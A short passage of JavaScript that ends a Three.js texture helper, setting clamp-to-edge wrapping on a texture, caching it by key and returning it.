  tex.wrapS = THREE.ClampToEdgeWrapping;
  tex.wrapT = THREE.ClampToEdgeWrapping;
  cache.set(key, tex);
  return tex;
}
